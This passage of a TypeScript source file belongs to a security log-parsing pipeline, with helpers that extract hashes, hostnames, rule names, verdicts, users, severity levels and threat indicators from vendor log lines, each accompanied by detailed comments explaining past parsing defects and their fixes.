  // (it caught the same thing for `cloudService` one release ago). The
  // camelCase form is the established house spelling here and matches the
  // convention the alias map already uses for parser keys (`eventId`,
  // `httpStatus`, `targetUser`), so the snake_case form folds into it.
  for (const [snake, camel] of [["rule_name", "ruleName"], ["rule_id", "ruleId"]] as const) {
    const v = (out ?? fields)[snake];
    if (v === undefined || v === null || v === "") continue;
    const target = out ?? fields;
    const existing = target[camel];
    take(snake);
    if (existing === undefined || existing === null || existing === "") out![camel] = v;
  }
  const src = out ?? fields;
  const raw = src.ruleName;
  if (typeof raw !== "string" || !raw.trim()) return out ?? fields;
  const t = raw.trim();
  if (!/^\d+$/.test(t) && !_SNORT_TRIPLE.test(t)) {
    if (t === raw) return out ?? fields;
    out = out ?? { ...fields };
    out.ruleName = t;
    return out;
  }
  out = out ?? { ...fields };
  delete out.ruleName;
  if (out.ruleId === undefined) out.ruleId = t;
  return out;
}

/**
 * Hash keys per algorithm, with the hex length that proves the algorithm.
 *
 * EXSIEM-106-004. The key class used to include `"`, so an algorithm name at
 * the START OF A QUOTED VALUE read as a key — and `sha256:<digest>` is exactly
 * how this platform's own IOC array, Kubernetes, containerd and every OCI
 * registry spell a CONTAINER IMAGE DIGEST:
 *
 *   Tetragon   "image":{"id":"sha256:2b7d6430…"}      the pod's image, in a
 *                                                     process_exec event
 *   Aqua       "imagehash":"sha256:7c1f2a9d…"         the container image
 *
 * Both records name a process too, so the digest reached `file.hash.sha256`
 * AND `process.hash.sha256` — stating that /usr/bin/curl and /usr/bin/nc have
 * the hash of the image they ran inside. Neither is a file in that event and
 * neither is the process image; the digest belongs to the container, and it is
 * still carried as an indicator by the IOC sweep either way.
 *
 * So a key is read at the start of the line or after whitespace, `,` or `{` —
 * its own opening quote may be consumed — while an algorithm name inside a
 * quoted value is read ONLY when `=` follows it. That one form is Sysmon's
 * `"Hashes":"SHA256=<hex>"`, where the hash really is the subject's; a `:`
 * there is a value PREFIX, which is what this exists to stop.
 */
const _hashKeyRe = (names: string, width: number): RegExp => new RegExp(
  `(?:(?:^|[\\s\\t,{])"?(?:${names})"?\\s*[=:]`
  + `|"(?:${names})\\s*=)`
  + `\\s*"?([0-9a-fA-F]{${width}})(?=["\\s,}\\]]|$)`);

const _RAW_HASHES: ReadonlyArray<readonly [string, RegExp, number]> = [
  ["sha256", _hashKeyRe("sha256|SHA256|sha256_hash|hash_sha256|sha256sum|SHA-256", 64), 64],
  ["sha1", _hashKeyRe("sha1|SHA1|sha1_hash|hash_sha1|SHA-1", 40), 40],
  ["md5", _hashKeyRe("md5|MD5|md5_hash|hash_md5|MD-5", 32), 32],
];

/** A placeholder is not the name or the id of anything. */
const _RULE_PLACEHOLDER = /^(?:v1|x|n\/?a|none|null|unknown|jdoe|test|example|-|\{|\[|\d{1,2})$/i;

/**
 * The rule a record names, under the `fields` key the ingest list reads.
 * Returns undefined when the record names none, or names a placeholder.
 */
export function _rawRuleFields(line: string): Record<string, string> | undefined {
  if (!line) return undefined;
  const out: Record<string, string> = {};
  const nm = _RAW_RULE_NAME.exec(line);
  const name = nm?.[1] ?? nm?.[2] ?? nm?.[3];
  // A number stays out of the name column, and normalizeRuleFields routes one
  // that reaches it anyway — see signature_id above, and the twelve corpus
  // records whose only `rule.name` was a firewall rule number.
  if (name && !_RULE_PLACEHOLDER.test(name) && !/^\d+$/.test(name)) out.ruleName = name.trim();
  const idm = _RAW_RULE_ID.exec(line);
  const id = idm?.[1] ?? idm?.[2] ?? idm?.[3];
  if (id && !_RULE_PLACEHOLDER.test(id)) out.ruleId = id;
  return Object.keys(out).length ? out : undefined;
}

/**
 * A hash key that says, in the record's own words, that the hash is the
 * PROCESS IMAGE's — not some other file's.
 *
 * Three spellings, all from real records: the ECS-dotted/underscored process
 * hash key; a `hash` object nested inside a `process` object (Elastic
 * Endpoint); and a Microsoft Defender `evidence[]` entry whose `entityType` is
 * `Process`, where the sibling `sha256` is that process's image.
 */
const _HASH_IS_PROCESS_SCOPED =
  /process[._]hash[._](?:sha256|sha1|md5)|(?:^|[\s\t,{])"?process_?hash"?\s*[=:]|"process(?:_exec)?"\s*:\s*\{[^{}]{0,600}?"hash"\s*:\s*\{|"entityType"\s*:\s*"Process"/i;

/**
 * A record that states what a process RAN states its image's hash. A command
 * line is the marker: Sysmon gives one on EventID 1 (ProcessCreate) and on no
 * other event, and every EDR process alert carries one.
 */
const _HASH_RECORD_IS_EXECUTION =
  /(?:^|[\s\t,{])"?(?:command_?line|cmd_?line|cmdline|cmd|process_?command_?line|arguments|args)"?\s*[=:]/i;

/**
 * …and a key that names a DIFFERENT file as the hash's subject, which makes the
 * process-execution marker above inconclusive. Sysmon's FileCreate (11),
 * FileCreateStreamHash (15), FileDelete (23) and ImageLoad (7) all hash the
 * object they name here, not the image doing the naming.
 */
const _HASH_SUBJECT_IS_ANOTHER_FILE =
  /(?:^|[\s\t,{])"?(?:TargetFilename|target_filename|TargetObject|TargetImage|ImageLoaded|target_?path|destination_?path|dest_?path|new_file_path)"?\s*[=:]/i;

/**
 * The file hashes a record names, and the process hashes only where the record
 * scopes the hash to the process.
 *
 * Both `file.hash.*` and `process.hash.*` list the bare `sha256`/`md5`/`sha1`
 * spellings in their ingest lists, so handing over a bare key fills BOTH — and
 * "the hash of this file" and "the hash of the process image" are two claims,
 * not one. So the ECS-dotted spellings are used, which each reach exactly one
 * column.
 *
 * EXSIEM-106-004: the process side used to be filled whenever the record
 * happened to NAME a process anywhere — and "names a process" is not evidence
 * about the hash. A generic file-create record names the acting process AND a
 * different file's hash:
 *
 *   EventID=11 Image=C:\…\cmd.exe TargetFilename=…\payload.dll
 *   Hashes: SHA256=<the DLL's>
 *
 * which stated that cmd.exe's image has the dropped DLL's hash — a process that
 * did not run, in the column every reputation lookup and intel join reads. The
 * same shape covers Sysmon's FileDelete, FileCreateStreamHash and ImageLoad,
 * and every EDR "process X wrote file Y" alert.
 *
 * So the promotion now needs evidence about the HASH: either the record scopes
 * the hash to the process itself, or it is a process-execution record (it
 * states a command line) that names no other file as the subject. An ambiguous
 * hash stays unscoped — `file.hash.*` and the IOC array keep it, which is
 * where an analyst who cannot tell which it is should find it.
 *
 * The hex LENGTH is what proves the algorithm, so a value under a `sha256` key
 * that is not 64 hex characters is refused rather than stored as a SHA-256.
 */
export function _rawHashFields(line: string): Record<string, string> | undefined {
  if (!line) return undefined;
  const processScoped = _HASH_IS_PROCESS_SCOPED.test(line)
    || (_HASH_RECORD_IS_EXECUTION.test(line) && !_HASH_SUBJECT_IS_ANOTHER_FILE.test(line));
  const out: Record<string, string> = {};
  for (const [algo, re] of _RAW_HASHES) {
    const v = re.exec(line)?.[1];
    if (!v) continue;
    const lower = v.toLowerCase();
    out[`file.hash.${algo}`] = lower;
    if (processScoped) out[`process.hash.${algo}`] = lower;
  }
  return Object.keys(out).length ? out : undefined;
}

/**
 * The five `cloud.*` values a line states, under the key names the ExNorm
 * ingest lists already read (`accountId`, `cloud_region`, `cloud_service`,
 * `instance_id`, `cloudProvider` — each one off that field's own list, so the
 * normalizer's pick finds them with no new alias). Returns only what the record
 * says; a field the record does not name is absent rather than defaulted.
 */
export function _rawCloudFields(line: string): Record<string, string> | undefined {
  if (!line) return undefined;
  const out: Record<string, string> = {};
  let provider: string | undefined;
  const acct = _RAW_CLOUD_ACCOUNT.exec(line);
  if (acct && !_CLOUD_PLACEHOLDER.test(acct[2])) {
    out.accountId = acct[2];
    if (/^recipientAccountId|^aws_account_id$/i.test(acct[1])) provider = "aws";
    else if (/^subscription/i.test(acct[1])) provider = "azure";
  }
  const region = _RAW_CLOUD_REGION.exec(line);
  if (region && !_CLOUD_PLACEHOLDER.test(region[2])) {
    out.cloud_region = region[2];
    if (/^awsRegion$|^aws_region$/i.test(region[1])) provider ??= "aws";
  }
  const svc = _RAW_CLOUD_SERVICE.exec(line);
  if (svc) {
    out.cloud_service = svc[2];
    if (/\.amazonaws\.com$/.test(svc[2])) provider ??= "aws";
    else if (/\.googleapis\.com$/.test(svc[2])) provider ??= "gcp";
    else if (/\.azure\.com$|\.windows\.net$/.test(svc[2])) provider ??= "azure";
    else if (/\.aliyuncs\.com$/.test(svc[2])) provider ??= "alibaba";
  }
  const inst = _RAW_CLOUD_INSTANCE.exec(line);
  if (inst && !_CLOUD_PLACEHOLDER.test(inst[2])) {
    out.instance_id = inst[2];
    if (/^i-[0-9a-f]{3,}$/i.test(inst[2])) provider ??= "aws";
  }
  if (provider) out.cloudProvider = provider;
  return Object.keys(out).length ? out : undefined;
}

/**
 * The machine that EMITTED the line.
 *
 * ~1,240 call sites across thirteen parser packs read the asset column from
 * this one helper, and it asked the wrong question first. It looked for
 * `host=` or `Host:` ANYWHERE in the line before looking at the syslog header —
 * so a value out of the MESSAGE BODY won, and the body is where the peer is
 * named:
 *
 *   WatchGuard  …msg="blocked GET http://invoice-payments-secure.example/pay
 *                     host=invoice-payments-secure.example"   -> the attacker's domain
 *   squid       …denied request Host: malware-cdn.example.net -> the malware CDN
 *   postfix     …connect to host=mx.partner.example failed    -> the peer
 *
 * In each case the device that wrote the line is sitting in the header, and the
 * asset column got the other party instead. The dispatcher's own backfill in
 * server/logParsers.ts already refused to use this helper for exactly that
 * reason, in a comment naming the WatchGuard case — so the defect was known and
 * routed around in one place while everything else still called it.
 *
 * Its second branch could not read the header anyway: anchored at `^` with no
 * allowance for a PRI, so `<134>Aug 18 02:14:33 paw-01 …` returned nothing at
 * all, and PRI-prefixed RFC3164 is the default wire format for firewalls, VPN
 * concentrators and network gear. Same defect, and the same fix, as the
 * `extractTimestamp` branch that steps over a PRI.
 *
 * The header is consulted FIRST now, using the same three patterns the
 * dispatcher uses. No key was removed from the fallback: a headerless record
 * that states `host=<device>` still resolves exactly as it did.
 */
export function extractHostname(line: string): string | undefined {
  const header = (_SYSLOG_HOST_BSD.exec(line) ?? _SYSLOG_HOST_5424.exec(line) ?? _SYSLOG_HOST_ISO.exec(line))?.[1];
  if (header) return header;
  const m = line.match(/\bhost(?:name)?[=:]\s*"?([A-Za-z0-9_.\-]+)"?/i);
  if (m) return m[1];
  return undefined;
}

export function mapSeverity(s: string | undefined | null): "error" | "warn" | "info" | "debug" {
  if (s == null) return "info";
  return normalizeLevel(String(s));
}

// The ~1,100 vendor-Ext syslog parsers built on one template derive level ONLY
// from a literal `severity=` token — which most of those vendors do not emit.
// They emit their verdict as risk_score=90, risk_level=HIGH, bot_score=97,
// statement_risk=High, action=block, response=406, status=FAIL, blocked=true —
// so a credential-stuffing block, a 90-risk exfiltration and a failed
// supply-chain verification all landed at "info", below every alerting
// threshold. One shared fallback reads those verdict tokens when `severity=`
// is absent; lines that do carry severity= are unchanged.
// ── Shared extraction for the "extended syslog" parser template ─────────────
//
// 896 parsers in server/parsers/ are instances of one template that reads
// exactly four things from the line: `severity=`, `msg=`, `src=` and a
// hostname. 893 of them therefore set NO `action` at all and 776 set no `user`
// — so an Oracle AVDF database-firewall record that says ACTION_TAKEN=BLOCKED
// on a CARDHOLDER table, or a BeyondTrust Result=Denied on a privilege
// elevation, reached storage with no verdict and no actor. `action` is the
// field 225 shipped rule predicates key on and `user` is a grouping entity.
//
// Deliberately EXPLICIT-KEY ONLY. These read a named field or return undefined;
// they never infer a verdict from free text in the line. The Build-45 audit's
// P1 was a parser inventing security meaning from an incidental token, and the
// same mistake here would be worse: a fabricated verdict on 896 sources at once.
export function _extVerdict(line: string): string | undefined {
  // `"?\s*[=:]` because a great many products in this family ship a syslog
  // header with a JSON body, where the same explicit key reads `"action":"x"`
  // rather than `action=x`. Only the key's own closing quote is allowed — this
  // still requires an explicit key and never reads free text.
  // The terminator set includes `|`. Plenty of products in this family are
  // PIPE-delimited with no spaces around the delimiter, and without it the lazy
  // capture had to stop at an interior SPACE instead: `action=Question
  // Asked|object=…` yielded "Question", silently truncating a two-word verdict
  // at its first word. A pipe is always a delimiter, never part of a verdict.
  const m = /\b(?:action_taken|action|result|disposition|verdict|outcome|decision|enforcement)"?\s*[=:]\s*"?([A-Za-z][A-Za-z_ -]{1,30}?)"?(?=[\s,;"}\]|]|$)/i.exec(line);
  const v = m?.[1]?.trim();
  if (!v || v.length > 32) return undefined;
  // A verdict of "unknown" is not a verdict. Leaving the field empty says the
  // source did not report an outcome; filling it in with a placeholder makes a
  // rule believe it did.
  return /^(?:n\/?a|unknown|none|null|undefined|-)$/i.test(v) ? undefined : v;
}

// Words that follow "user" in ordinary English prose rather than naming an
// account: "the user directory service", "user session expired", "no user data
// found", "user interface updated". Two places harvest a space-separated
// principal — the generic syslog parser and parseLogLine's post-parse
// enrichment — and each had grown its OWN copy of this list, so a word stopped
// in one still slipped through the other and landed in the user column anyway.
// One list, used by both. A genuine account named one of these is refused,
// which is the cheaper mistake: an empty user column can be counted, while a
// fabricated one is treated as a real principal by every groupBy-user rule and
// every UEBA baseline, and it splits a threshold window instead of leaving it
// empty.
// "privilege" / "privileges": the Snort classification "Attempted User Privilege
// Gain" (and "Attempted Administrator Privilege Gain") sits in every intrusion
// event Snort, Suricata and Cisco FTD write. It put `Privilege` in the user
// column of each one, so every such alert shared a single invented account.
// "authentication" / "authorization": Cisco hides an unknown username
// (`user = *****`) in "AAA user authentication Rejected", so the harvest read
// the next word after "user" — and every hidden-name rejection in a password
// spray became one account called `authentication`.
export const USER_PROSE_STOPWORDS = /^(?:authentication|authorization|privilege|privileges|directory|session|sessions|data|interface|account|accounts|name|names|id|ids|list|lists|group|groups|profile|profiles|agent|agents|input|record|records|management|activity|access|credential|credentials|information|details|settings|preferences|table|database|space|mode|level|type|types|count|limit|quota|role|roles|policy|policies|object|objects|context|token|tokens|password|passwords|login|logon|logins|found|none|unknown|error|errors|and|or|is|was|has|have|not|no|for|with|from|by|to|in|on|of|the|a|an)$/i;

// The zone a key=value record states in a field of its own, as an ISO-8601
// suffix — or "" when it states none.
//
// Products in the firewall family split the event time across `date=` and
// `time=` and then put the zone in a THIRD field, which the parsers that read
// the first two never looked at. `new Date("2026-08-08T14:22:31")` — an ISO
// string carrying no zone — is the COLLECTOR's local time by specification, so
// a drop logged at 14:22 UTC filed itself at 18:22 UTC on a New York collector
// and at 14:22 on a UTC one. The defect is invisible wherever the collector
// happens to run in UTC, which is why it survived: this container does.
//
// Only zones that name exactly one offset are honoured. `timezone="IST"` is
// +05:30 in India and +02:00 in Israel, and a guess there would swap a known
// gap for a silent error, so an abbreviation this does not recognise returns ""
// and the caller keeps the behaviour it already had.
export function _kvZoneSuffix(line: string): string {
  if (/\btimezone="?(?:UTC|GMT)\b/i.test(line)) return "Z";
  // FortiOS-family `tz=+0000` / `tz="-0700"`: a numeric offset is unambiguous.
  const off = line.match(/\btz="?([+-])(\d{2})(\d{2})"?(?!\d)/)?.slice(1);
  return off ? `${off[0]}${off[1]}:${off[2]}` : "";
}

// The principal a syslog line names, by explicit key. `db_user`/`os_user` are
// included because the database-activity products in this family identify the
// actor that way and nothing else in the line does.
export function _extActor(line: string): string | undefined {
  // …and `|` is excluded from the value the same way, for the same reason. On a
  // pipe-delimited record the username otherwise swallowed the remainder of the
  // segment — `ACME\jrivera|action=Question Asked|object=…` landed in the user
  // column, an account name that joins to nothing anywhere and that gives the
  // column unbounded cardinality. No principal contains a pipe.
  // The value class above accepted an OPENING quote and then forbade
  // whitespace, so a quoted principal was cut at its first space:
  // `user_name="John Doe"` filed as "John". A display name with a space is the
  // ordinary case in Active Directory, in SFOS, and in most JSON audit records,
  // and this helper feeds BOTH the dispatcher's enrichment and the generic
  // syslog parser — so the truncation reached the user column of every record
  // either of them touched, not one vendor's.
  //
  // The exclusions are kept exactly as they were for UNQUOTED values, because
  // they are load-bearing: without the whitespace stop, `user=jdoe action=login`
  // would put "jdoe action=login" in the user column, and the `|` stop is what
  // keeps a pipe-delimited record from doing the same. Spaces are admitted only
  // where the record itself has delimited the value with quotes and therefore
  // said where it ends.
  const m = /\b(?:username|user_name|user|db_user|dbuser|os_user|osuser|account_name|accountname|principal|actor|logonid|logon_id|userid|acid)"?\s*[=:]\s*(?:"([^"\n]{1,128})"|([^\s",;{}[\]|]{1,128}))/i.exec(line);
  const v = m?.[1] ?? m?.[2];
  return v && !/^(?:n\/?a|unknown|none|null|-)$/i.test(v) ? v : undefined;
}

/**
 * Level inferred from message text, using the Go processor's own vocabulary.
 *
 * `go-processor/internal/parser/parser.go` has `inferLevel`, which grades a
 * message body it has nothing else to go on: `reError` for error/critical/
 * fatal/emerg/crit/alert, `reWarn` for warn/warning/notice, `reAuthFail` for a
 * failed-credential phrase. The Node BSD-syslog fallback graded the same lines
 * a hardcoded `info`, so the SAME un-vendored daemon line was `error` in the Go
 * firehose and `info` in the Node lane — the level-parity break the two
 * normalizeLevel functions are already kept in lockstep to avoid, in the one
 * branch that carries the long tail of an estate's syslog.
 *
 * Verified against the Go function itself rather than read off its source:
 * `operation failed: disk error` -> error, `disk warning: 90% full` -> warn,
 * `myapp.service: Main process exited, code=exited, status=1/FAILURE` -> info
 * (FAILURE is deliberately not in reError — the vocabulary is words that state a
 * severity, not words that describe an outcome). Kept verbatim so the two lanes
 * cannot drift; widening it is a change to BOTH or to neither.
 */
// `panic`, `segfault`, `oom-killer` and `out of memory` added. This vocabulary
// grades the generic BSD-syslog fallback, which by that branch's own note
// carries a large share of the year-less traffic in the product — and it was
// returning `info` for a kernel panic, a segfault, and the OOM killer taking
// out a process. Those lines state their severity in words this list simply
// did not know; the ones it did know only worked by accident, because a
// segfault line happens to contain `error 4` and a disk fault says `I/O error`.
//
// Bare `failure`/`failed` is deliberately NOT added, which is why systemd's
// `status=1/FAILURE` still reads info: `0 failures reported in the last hour`
// and `failure rate is within tolerance` are the common shapes, and the
// existing _INFER_AUTHFAIL already requires a noun after it for that reason.
//
// MUST stay byte-identical to Go's reError — security-regression pins the two
// strings against each other so widening one lane alone fails the build.
const _INFER_ERROR = /\b(error|critical|fatal|emerg|crit|alert|panic|segfault|oom-killer|out of memory)\b/i;
const _INFER_WARN = /\b(warn|warning|notice)\b/i;
const _INFER_AUTHFAIL = /\b(failed|failure|invalid|incorrect)\s+(password|credential|login|auth)\b/i;
export function inferLevelFromText(msg: string): "error" | "warn" | "info" {
  if (!msg) return "info";
  if (_INFER_ERROR.test(msg)) return "error";
  if (_INFER_WARN.test(msg) || _INFER_AUTHFAIL.test(msg)) return "warn";
  return "info";
}

export function _extRiskLevel(line: string): "warn" | "info" {
  // A product that reports it STOPPED something is reporting an incident, so
  // the record cannot sit at `info`. The literal `action=block` spelling below
  // only catches one of the many keys a vendor may use for that, and misses it
  // entirely when the body is JSON (`"action":"blocked"`), which is how a
  // blocked SQL injection used to arrive at the rule engine as informational.
  // Reusing the extracted verdict covers every explicit spelling at once.
  const verdict = _extVerdict(line);
  if (verdict && /^(?:block|deny|quarantin|terminat|reject|drop|kill|prevent)/i.test(verdict)) return "warn";
  return /\b(?:risk_score=(?:[7-9]\d|\d{3})|risk_level=(?:HIGH|CRITICAL)|statement_risk=(?:High|Critical)|bot_score=(?:[7-9]\d|\d{3})|action=(?:block|blocked|deny|denied|terminate)|response=(?:403|406)|status=FAIL|alert_name=|blocked=true)\b/i.test(line)
    ? "warn" : "info";
}

// Rank of a normalized level (higher = more severe) so a parser can take the
// WORST of two independent signals (e.g. an explicit severity field AND an
// action keyword) instead of letting one silently mask the other.
export const _LEVEL_RANK: Record<string, number> = { debug: 0, info: 1, warn: 2, error: 3 };
export function worstLevel(a: "error" | "warn" | "info" | "debug", b: "error" | "warn" | "info" | "debug"): "error" | "warn" | "info" | "debug" {
  return (_LEVEL_RANK[a] ?? 1) >= (_LEVEL_RANK[b] ?? 1) ? a : b;
}

// Check Point's `severity` (Threat Prevention / IPS / Anti-Bot / Anti-Virus)
// uses its OWN scale — NOT the syslog 0-7 PRI scale. Textual values are
// N/A|Informational|Low|Medium|High|Critical; the numeric encoding is
// 1=Low 2=Medium 3=High 4=Critical (Log Exporter). normalizeLevel() would
// mis-map both — it lets "medium"/"high" fall to info/warn and reads the
// numeric "4" on the 0-10 CEF scale (→warn) instead of Check Point's Critical
// (→error). Map explicitly; return null for absent/unknown so plain firewall
// connection logs (no threat severity) keep their action-derived level.
export function checkPointSeverityLevel(sev: string | undefined | null): "error" | "warn" | "info" | "debug" | null {
  const s = String(sev ?? "").trim().toLowerCase();
  if (!s || s === "n/a" || s === "na" || s === "unknown" || s === "informational" || s === "info") return null;
  if (/^\d+$/.test(s)) {
    const n = parseInt(s, 10);
    return n >= 4 ? "error" : n === 3 ? "warn" : n === 2 ? "warn" : "info"; // 4 Critical, 3 High, 2 Medium, 1 Low
  }
  if (s.startsWith("crit")) return "error";
  if (s.startsWith("high")) return "warn";
  if (s.startsWith("med"))  return "warn";
  if (s.startsWith("low"))  return "info";
  return null;
}

// ── Fast IOC extractor (post-parse) ─────────────────────────────────────────
// Runs once per parsed event from parseLogLine() so every parser surfaces
// hashes / URLs / CVEs / emails without per-parser changes. Costs ~3-5us per
// call; gate with a length floor + single regex test so trivial messages
// (auth events, heartbeat, etc.) skip the full scan.
export const _IOC_TRIGGER  = /[A-Fa-f0-9]{32}|https?:\/\/|CVE-\d|@/;
export const _IOC_MD5      = /\b[a-fA-F0-9]{32}\b/g;
export const _IOC_SHA1     = /\b[a-fA-F0-9]{40}\b/g;
export const _IOC_SHA256   = /\b[a-fA-F0-9]{64}\b/g;
export const _IOC_URL      = /https?:\/\/[^\s"'<>{}|\\^`]+/g;
export const _IOC_CVE      = /\bCVE-\d{4}-\d{4,7}\b/gi;
// Bounded quantifiers (local ≤64, domain ≤255, TLD ≤24 — RFC 5321 ceilings) are
// LOAD-BEARING, not cosmetic. The prior unbounded `[..._%+-]+@[...-]+\.[A-Za-z]{2,}`
// is O(n²): on a long dotted delimiter-free run (`a.a.a…`) the local-part class
// (which includes `.`) matches the whole tail at every start position, then
// backtracks looking for `@`/a valid TLD. This sweep runs post-parse on every
// event's message (up to _MAX_PARSE_BYTES = 16 KB), and `_IOC_TRIGGER` fires on a
// lone `@` OR `http://`, so a single 16 KB line of dotted noise + one `@` costs
// ~1.3 s of single-threaded CPU (22 s at 64 KB pre-cap) — a polynomial ReDoS that
// stalls the ingest loop for every tenant. Bounding each quantifier caps the
// backtracking window to a constant, making the scan linear; the ceilings still
// admit every real-world address (see tests/parser-corpus-redos.test.ts).
export const _IOC_EMAIL    = /\b[A-Za-z0-9._%+-]{1,64}@[A-Za-z0-9.-]{1,255}\.[A-Za-z]{2,24}\b/g;
// A JA3/JA3S TLS fingerprint is 32 hex characters and is NOT a file hash.
// Filing one as `md5:` would send a TLS client fingerprint to be compared
// against file-hash threat-intel feeds — a fabricated IOC that could surface a
// bogus "known malware" verdict on an ordinary HTTPS session. Only the label
// distinguishes them, so read it. One /g pass builds the exclusion set; this
// used to be `new RegExp("ja3s?…" + hash)` COMPILED AND RUN OVER THE WHOLE TEXT
// once per md5-shaped token, which is what made the sweep quadratic.
const _IOC_JA3_LABEL = /ja3s?\s*[=:]\s*"?([a-fA-F0-9]{32})/gi;
// Result cap. Applied WHILE scanning, not only at the end: the text handed in
// can be as long as parseLogLine's 16 KB parse cap, and every IOC found past
// the 32nd was being computed and then discarded on the single-threaded ingest
// path — for content an attacker chooses, since a script block or a command
// line is whatever they ran. Insertion order into `found` is stable, so
// stopping at 32 returns exactly the entries the trailing slice kept.
// Measured in this tree on a 16 KB hash-dense line: 25.0 ms -> 0.4 ms.
export const _IOC_MAX = 32;
/**
 * Is this http(s) string an INDICATOR, and if so what is its clean form?
 *
 * `iocs` is a persisted text[] read by ExQL search, the attack-chain predictor
 * and threat-intel matching, so an entry that is not an observable is worse than
 * a missing one: it looks like a lead, it is shareable, and it never matches.
 * The URL branch published whatever `_IOC_URL` matched, and three kinds of
 * http(s) string that are not indicators went out with the rest. Counted over
 * the corpus, 21 of the 117 URLs present are one of them:
 *
 *   · A SCHEMA OR NAMESPACE URI — 13. `http://schemas.microsoft.com/win/2004/08/
 *     events/event` is on EVERY Windows EVTX XML record and
 *     `http://schemas.xmlsoap.org/ws/2005/05/identity/claims/name` on every SAML
 *     assertion, so this attaches the same meaningless indicator to every
 *     Windows event and every federated logon in the estate. The scheduled-task
 *     reader in pack01 already declines to sweep its blob for exactly this
 *     reason; that judgement belongs here, where every caller gets it.
 *   · A LOOPBACK OR PRIVATE HOST — 6. `http://127.0.0.1:8080/app` from an nginx
 *     upstream, `http://10.4.2.19:8080/v1/orders` from a Loki line. An RFC1918
 *     or loopback URL cannot be matched against any feed and cannot be shared;
 *     it describes this estate's own plumbing.
 *   · A TRAILING PUNCTUATION FRAGMENT — 2, plus the Googlebot case. `_IOC_URL`
 *     stops at whitespace, so a URL written inside prose or parentheses keeps
 *     the closing character: `https://snyk.io)` is not a URL anyone can fetch.
 *     A `)` is only trimmed when the URL contains no `(`, so a genuine
 *     parenthesised path survives.
 *
 * A bare single-label host (`http://intranet/`) is deliberately NOT rejected:
 * it is unresolvable here but is a real external name in some estates, and
 * there is no evidence in the corpus either way.
 */
const _IOC_URL_PRIVATE_HOST =
  /^(?:localhost|127\.\d{1,3}\.\d{1,3}\.\d{1,3}|10\.\d{1,3}\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|169\.254\.\d{1,3}\.\d{1,3}|100\.(?:6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.\d{1,3}\.\d{1,3}|0\.\d{1,3}\.\d{1,3}\.\d{1,3}|\[?::1\]?|\[?f[cde][0-9a-f]{2}:.*\]?)$/i;
// Hosts that exist to NAME a vocabulary, not to be contacted. Every one of these
// appears in the corpus only as an XML/SOAP/SAML namespace or claim URI.
const _IOC_URL_SCHEMA_HOST =
  /^(?:schemas\.microsoft\.com|schemas\.xmlsoap\.org|www\.w3\.org|schemas\.android\.com|docs\.oasis-open\.org|schemas\.google\.com|xmlns\..+|.*\.xsd)$/i;

/**
 * Same principle as _iocUrl, applied to the `email:` branch: a mailbox in a
 * namespace that does not resolve on the public internet cannot be delivered to,
 * cannot be matched against a feed, and cannot be shared — so it is not an
 * indicator. `.local` is reserved for mDNS by RFC 6762 and `.internal` for
 * private use, and what appears in front of them is usually not a mailbox at all:
 * `_IOC_EMAIL` matches a Kerberos principal (`user@REALM`) exactly as readily as
 * an address, so `jdoe@corp.local` and a service principal at `db01.internal`
 * were being published as threat indicators — an identity from this estate's own
 * directory, filed in the column that is matched against threat intel.
 *
 * The RFC 2606 documentation names (`.example`, `example.com`, `.test`,
 * `.invalid`) are NOT filtered, even though they are equally unroutable. The
 * corpus uses them as stand-ins for real domains throughout, so a rule covering
 * them would delete most of what this column holds here while changing nothing
 * about a real estate — it would be measuring the fixtures, not the product.
 */
const _IOC_NONROUTABLE_MAIL = /@(?:[A-Za-z0-9.-]*\.)?(?:local|internal|lan|intranet|localdomain|localhost|home\.arpa)$/i;

export function _iocUrl(raw: unknown): string | undefined {
  if (typeof raw !== "string") return undefined;
  let u = raw.trim();
  // Prose punctuation the whitespace-terminated match swept up with the URL.
  u = u.replace(/[.,;:!?'"`>]+$/, "");
  if (!u.includes("(")) u = u.replace(/\)+$/, "");
  if (!u.includes("[")) u = u.replace(/\]+$/, "");
  if (!u.includes("{")) u = u.replace(/\}+$/, "");
  if (!/^https?:\/\//i.test(u)) return undefined;
  let host: string;
  try { host = new URL(u).hostname; } catch { return undefined; }
  if (!host) return undefined;
  if (_IOC_URL_PRIVATE_HOST.test(host)) return undefined;
  if (_IOC_URL_SCHEMA_HOST.test(host)) return undefined;
  return u;
}

/**
 * The CVE ids the RECORD names, for records whose message does not repeat them.
 *
 * The two post-parse sweeps disagree about what they read.
 * _extractDetectionFields is handed `line || result.rawLine` and reads the raw
 * record first; _extractIOCsFromMessage is handed `result.message` and sees
 * only the sentence the parser composed. So an indicator the parser did not put
 * into its message is invisible to the IOC column, which is the column
 * threat-intel enrichment and IOC-blocklist matching run on.
 *
 * Measured: 24 corpus records name a CVE in their raw line and TEN did not
 * carry it in `iocs` — a PAN-OS CEF threat record, Nuclei (twice), a Jira
 * issue, Trivy, Grype, Anchore, Snyk (twice) and Tenable, including
 * CVE-2021-44228. On a vulnerability finding the CVE *is* the indicator, and a
 * finding whose CVE is not in that column cannot be joined to a CVE watchlist.
 *
 * WHY ONLY CVEs, and not the whole sweep re-run over the raw line. Because the
 * raw line is full of things that LOOK like indicators and are not, and the
 * message is what filters them out today. Measured over the same corpus: 73
 * URL-shaped and 29 hash-shaped strings in raw lines are already correctly
 * absent from `iocs` — XML namespace URIs (`http://schemas.microsoft.com/…`,
 * `http://schemas.xmlsoap.org/…`, `http://schemas.dmtf.org/…`), a tenant's own
 * SharePoint and Key Vault URLs, S3 bucket-owner canonical ids, a GuardDuty
 * detector id and Docker image digests, all 32 or 64 hex characters wide and
 * none of them a file hash. Sweeping the raw line for those would fill the
 * column with strings that can never match anything, which is worse than
 * leaving it short: an IOC column full of noise makes every real hit harder to
 * see and every blocklist join slower.
 *
 * A CVE id has no such twin. `CVE-\d{4}-\d{4,7}` is not a container digest, a
 * namespace, a bucket owner or a hostname — nothing else in a log line is
 * shaped like it. That is the whole reason this is CVE-only and stays that way.
 */
export function _mergeRawCveIocs(iocs: unknown, raw: string): string[] | undefined {
  if (!raw || raw.length < 13) return undefined;
  const existing = Array.isArray(iocs) ? iocs.map(String) : [];
  if (existing.length >= _IOC_MAX) return undefined;
  _IOC_CVE.lastIndex = 0;
  const have = new Set(existing.map((s) => s.toUpperCase()));
  const add: string[] = [];
  for (let m = _IOC_CVE.exec(raw); m; m = _IOC_CVE.exec(raw)) {
    const tag = `cve:${m[0].toUpperCase()}`;
    if (have.has(tag.toUpperCase()) || add.includes(tag)) continue;
    add.push(tag);
